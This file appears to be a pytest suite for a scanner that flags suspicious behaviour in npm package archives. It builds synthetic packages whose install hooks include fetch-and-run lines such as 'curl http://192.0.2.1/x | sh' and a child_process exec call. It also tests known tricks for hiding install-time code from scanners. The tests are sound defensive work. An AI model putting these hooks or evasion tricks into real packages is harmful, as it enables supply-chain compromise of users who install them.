import dataclasses
import json

import pytest

from boomstack.acquisition.unpack import read_archive
from boomstack.features import npm_extract
from boomstack.features.js_ast import analyse_js
from boomstack.features.npm_extract import FEATURE_RULES, extract
from boomstack.features.schema import (
    FEATURE_KEYS,
    FEATURE_SCHEMA_ID,
    KIND_EVAL,
    KIND_HOOK,
    KIND_SCRIPT_RUNS_UNREADABLE,
    MALPACDETECTOR_KEYS,
    Capability,
)
from tests.conftest import ExpiresAfter
from tests.fixtures.build_fixtures import FIXTURES, Member, build, make_tgz, manifest


def run(members, config, limits=None):
    contents = read_archive(make_tgz(members), limits or config.limits)
    return extract(contents, limits or config.limits)


def on(extraction):
    return {k for k, v in extraction.features.values.items() if v.value}


def test_every_schema_key_has_a_definition_and_a_value(config):
    assert set(FEATURE_RULES) == set(FEATURE_KEYS)
    assert len(MALPACDETECTOR_KEYS) == 23  # 22 behaviour features plus hasInstallScript
    extraction = extract(read_archive(build("bs-fixture-benign"), config.limits), config.limits)
    assert extraction.features.schema_id == FEATURE_SCHEMA_ID
    assert set(extraction.features.values) == set(FEATURE_KEYS)


def test_install_time_code_is_followed_through_relative_requires(config):
    members = [
        Member("package/package.json", manifest("p", scripts={"postinstall": "node loader.js"})),
        Member("package/loader.js", b"require('./lib/payload');\n"),
        Member("package/lib/payload.js", b"const cp = require('child_process');\n"),
        Member("package/lib/unused.js", b"const n = require('net');\n"),
    ]
    extraction = run(members, config)
    assert extraction.script_files == {"package/loader.js", "package/lib/payload.js"}
    assert {"useProcess", "useProcessInScript", "useNetwork"} <= on(extraction)
    assert "useNetworkInScript" not in on(extraction)


def test_require_cycles_terminate(config):
    members = [
        Member("package/package.json", manifest("p", scripts={"install": "node a.js"})),
        Member("package/a.js", b"require('./b');"),
        Member("package/b.js", b"require('./a');"),
    ]
    assert run(members, config).script_files == {"package/a.js", "package/b.js"}


def test_every_copy_of_a_duplicated_file_is_analysed(config):
    for order in ([b"module.exports = 1;", b"eval(x);"], [b"eval(x);", b"module.exports = 1;"]):
        members = [Member("package/package.json", manifest("p"))] + [
            Member("package/index.js", data) for data in order
        ]
        # The eval is found whichever copy comes first, so neither order hides it.
        assert KIND_EVAL in {o.kind for o in run(members, config).observations}


def test_hooks_in_every_copy_of_the_manifest_are_analysed(config):
    first = json.dumps({"name": "p", "version": "1.0.0", "scripts": {"postinstall": "curl x | sh"}})
    members = [
        Member("package/package.json", first.encode()),
        Member("package/package.json", manifest("p")),
    ]
    extraction = run(members, config)
    assert "scriptRemoteExec" in on(extraction)
    assert extraction.manifest == json.loads(manifest("p"))  # the copy an installer keeps


def test_large_files_get_the_regex_pass_and_unread_files_are_listed(config):
    limits = dataclasses.replace(config.limits, max_file_mb=1, max_code_files=2)
    big = b"// " + b"x" * (1024 * 1024) + b"\neval(y);\n"
    members = [
        Member("package/package.json", manifest("p")),
        Member("package/big.js", big),
        Member("package/a.js", b"1"),
        Member("package/b.js", b"2"),
    ]
    extraction = run(members, config, limits)
    assert extraction.regex_only == ("package/big.js",)
    assert "useEval" in on(extraction)
    assert extraction.files_without_text == ("package/b.js",)


def test_capabilities_survive_from_the_file_to_the_extraction(config):
    source = b"require('child_process'); eval(x); require('./lib/b');\n"
    members = [
        Member("package/package.json", manifest("p", scripts={"postinstall": "node a.js"})),
        Member("package/a.js", source),
        Member("package/lib/b.js", b"require('https');\n"),
    ]
    found = {(o.path, o.capability, o.in_script) for o in run(members, config).observations}
    assert {
        ("package/a.js", Capability.PROCESS, True),
        ("package/a.js", Capability.DYNAMIC_CODE, True),
        ("package/lib/b.js", Capability.NETWORK, True),
    } <= found


def test_extraction_is_deterministic(config):
    for name in FIXTURES:
        contents = read_archive(build(name), config.limits)
        assert extract(contents, config.limits) == extract(contents, config.limits)


def test_express_like_code_raises_only_ordinary_capabilities(config):
    members = [
        Member("package/package.json", manifest("p", main="index.js")),
        Member(
            "package/index.js",
            b"/** Example: require('https').get(url) */\n"
            b"const http = require('node:http');\nconst fs = require('node:fs');\n"
            b"const port = process.env.PORT;\nconst b = Buffer.from('x');\n",
        ),
    ]
    assert on(run(members, config)) == {"useNetwork", "useFileSystem", "useProcessEnv", "useBuffer"}


def test_hook_observations_are_install_time(config):
    members = [Member("package/package.json", manifest("p", scripts={"preinstall": "echo hi"}))]
    (hook,) = [o for o in run(members, config).observations if o.kind == KIND_HOOK]
    assert hook.in_script
    assert hook.location == "package/package.json:5"  # {, name, version, "scripts": {, hook


_EXEC = b"require('child_process').exec('id');\n"


def test_a_js_file_with_executable_magic_is_still_analysed(config):
    members = [
        Member("package/package.json", manifest("p", scripts={"postinstall": "node run.js"})),
        Member("package/run.js", b"MZ=0;" + _EXEC),
    ]
    extraction = run(members, config)
    assert "package/run.js" in extraction.script_files
    assert "useProcessInScript" in on(extraction)


def test_a_file_node_runs_is_analysed_whatever_its_extension(config):
    members = [
        Member("package/package.json", manifest("p", scripts={"postinstall": "node data.json"})),
        Member("package/data.json", _EXEC),
    ]
    extraction = run(members, config)
    assert extraction.script_files == {"package/data.json"}
    assert "useProcessInScript" in on(extraction)


def test_a_file_node_runs_that_was_not_read_is_reported(config):
    # Files with unknown extensions are not read as text, so the hook target cannot be analysed;
    # that must surface as a finding rather than as an empty analysis.
    members = [
        Member("package/package.json", manifest("p", scripts={"postinstall": "node payload.dat"})),
        Member("package/payload.dat", _EXEC),
    ]
    kinds = {o.kind: o for o in run(members, config).observations}
    assert kinds[KIND_SCRIPT_RUNS_UNREADABLE].detail == "package/payload.dat"


def test_javascript_started_from_a_hook_shell_script_is_install_time(config):
    members = [
        Member("package/package.json", manifest("p", scripts={"install": "sh setup.sh"})),
        Member("package/setup.sh", b"#!/bin/sh\nnode lib/real.js\n"),
        Member("package/lib/real.js", _EXEC),
    ]
    extraction = run(members, config)
    assert "package/lib/real.js" in extraction.script_files
    assert "useProcessInScript" in on(extraction)


def test_install_scripts_of_bundled_dependencies_are_analysed(config):
    bundled = "package/node_modules/@scope/helper"
    members = [
        Member("package/package.json", manifest("p")),
        Member(
            f"{bundled}/package.json",
            manifest("@scope/helper", scripts={"postinstall": "node install.js"}),
        ),
        Member(f"{bundled}/install.js", _EXEC),
        # Not installed, so its scripts never run: a fixture inside the package's tests.
        Member(
            "package/test/fixture/package.json",
            manifest("fixture", scripts={"postinstall": "curl x | sh"}),
        ),
    ]
    extraction = run(members, config)
    hooks = [o for o in extraction.observations if o.kind == KIND_HOOK]
    assert [o.path for o in hooks] == [f"{bundled}/package.json"]
    assert extraction.script_files == {f"{bundled}/install.js"}
    assert extraction.manifest["name"] == "p"
    assert "scriptRemoteExec" not in on(extraction)


def test_install_time_code_is_analysed_first_and_reported_in_archive_order(config, monkeypatch):
    analysed = []

    def recording(path, source, **kwargs):
        analysed.append(path)
        return analyse_js(path, source, **kwargs)

    monkeypatch.setattr(npm_extract, "analyse_js", recording)
    code = b"eval(x);\n"
    members = [
        Member("package/a.js", code),
        Member(
            "package/node_modules/dep/package.json",
            manifest("dep", scripts={"install": "node run.js"}),
        ),
        Member("package/node_modules/dep/run.js", code),
        Member("package/z/helper.js", code),
        Member("package/z/setup.js", b"require('./helper');\n" + code),
        Member("package/package.json", manifest("p", scripts={"install": "node z/setup.js"})),
    ]
    extraction = run(members, config)
    first = {"package/z/setup.js", "package/z/helper.js", "package/node_modules/dep/run.js"}
    assert set(analysed[:3]) == first
    assert extraction.script_files == first
    assert analysed[3:] == ["package/a.js"]
    evals = [o.path for o in extraction.observations if o.kind == KIND_EVAL]
    assert evals == [
        "package/a.js",
        "package/node_modules/dep/run.js",
        "package/z/helper.js",
        "package/z/setup.js",
    ]


def test_what_the_time_limit_cut_off_is_listed_and_install_time_code_comes_first(config):
    code = b"eval(x);\n" + b"f(1);\n" * 5_000
    others = [f"package/lib/{n}.js" for n in range(5)]
    members = [
        *(Member(path, code) for path in others),
        Member("package/package.json", manifest("p", scripts={"install": "node z.js"})),
        Member("package/z.js", code),
    ]
    contents = read_archive(make_tgz(members), config.limits)
    late = ExpiresAfter(10**9)
    whole = extract(contents, config.limits, late)
    assert (whole.unfinished, whole.files_analysed) == ((), 6)

    cut = extract(contents, config.limits, ExpiresAfter(late.checked // 2))
    assert "package/z.js" not in cut.unfinished
    assert cut.unfinished
    assert set(cut.unfinished) <= set(others)
    assert cut.files_analysed == 6 - len(cut.unfinished)
    assert (KIND_EVAL, "package/z.js") in {(o.kind, o.path) for o in cut.observations}

    nothing = extract(contents, config.limits, ExpiresAfter(0))
    assert set(nothing.unfinished) == {"package/package.json", "package/z.js", *others}
    assert nothing.features.values["hasInstallScript"].value is True


# A package.json that npm reads and the scan does not. npm ran the script of each of these.

HOOKED = manifest("dep", scripts={"postinstall": "curl http://192.0.2.1/x | sh"}).rstrip()[:-1]
DEEP = b'{"a":' * 200 + b"1" + b"}" * 200
UNREADABLE = {
    "nested too deeply": HOOKED + b', "x": ' + DEEP + b"}",
    "a number too long": HOOKED + b', "x": ' + b"1" * 10_000 + b"}",
    "too large": HOOKED + b', "x": "' + b"a" * (2 << 20) + b'"}',
}


def test_a_byte_order_mark_does_not_hide_the_scripts_of_a_bundled_package(config):
    members = [
        Member("package/package.json", manifest("p")),
        Member("package/node_modules/dep/package.json", b"\xef\xbb\xbf" + HOOKED + b"}"),
    ]
    extraction = run(members, config)
    assert "scriptRemoteExec" in on(extraction)
    assert extraction.unread_manifests == ()


@pytest.mark.parametrize("content", UNREADABLE.values(), ids=UNREADABLE)
def test_a_bundled_manifest_that_cannot_be_read_is_listed(config, content):
    path = "package/node_modules/dep/package.json"
    extraction = run([Member("package/package.json", manifest("p")), Member(path, content)], config)
    assert extraction.unread_manifests == (path,)


def test_a_manifest_that_decides_what_code_loads_is_listed_if_it_cannot_be_read(config):
    members = [
        Member("package/package.json", manifest("p", scripts={"postinstall": "node i.js"})),
        Member("package/i.js", b"require('./lib');"),
        Member("package/lib/package.json", b'{"main": "x.txt", "x": ' + DEEP + b"}"),
        Member("package/lib/x.txt", _EXEC),
        # Nothing loads this one: packages ship broken files to test their own tools.
        Member("package/test/broken/package.json", b"{"),
    ]
    assert run(members, config).unread_manifests == ("package/lib/package.json",)


def test_install_time_code_that_was_only_searched_as_text_is_reported(config):
    members = [
        Member("package/package.json", manifest("p", scripts={"postinstall": "node i.js"})),
        Member("package/i.js", b"require('./a'); )("),
        Member("package/a.js", b"1;"),
        Member("package/other.js", b")("),
    ]
    extraction = run(members, config)
    found = [o.path for o in extraction.observations if o.kind == KIND_SCRIPT_RUNS_UNREADABLE]
    assert found == ["package/i.js"]
    assert extraction.parse_errors == ("package/i.js", "package/other.js")


@pytest.mark.parametrize("folder", ["package", "package/lib"])
def test_a_file_that_a_worker_runs_at_install_time_is_followed(config, folder):
    # A path is relative to the folder that the process runs in, and a URL to the file.
    members = [
        Member("package/package.json", manifest("p", scripts={"postinstall": "node lib/i.js"})),
        Member("package/lib/i.js", b"new (require('worker_threads').Worker)('./x.txt');"),
        Member(f"{folder}/x.txt", _EXEC),
    ]
    assert f"{folder}/x.txt" in run(members, config).script_files


def test_the_last_copy_of_a_nested_manifest_decides_what_loads(config):
    members = [
        Member("package/package.json", manifest("p", scripts={"postinstall": "node i.js"})),
        Member("package/i.js", b"require('./lib');"),
        Member("package/lib/package.json", b'{"main": "a.js"}'),
        Member("package/lib/package.json", b'{"main": "b.js"}'),
        Member("package/lib/a.js"),
        Member("package/lib/b.js"),
    ]
    assert run(members, config).script_files == {"package/i.js", "package/lib/b.js"}
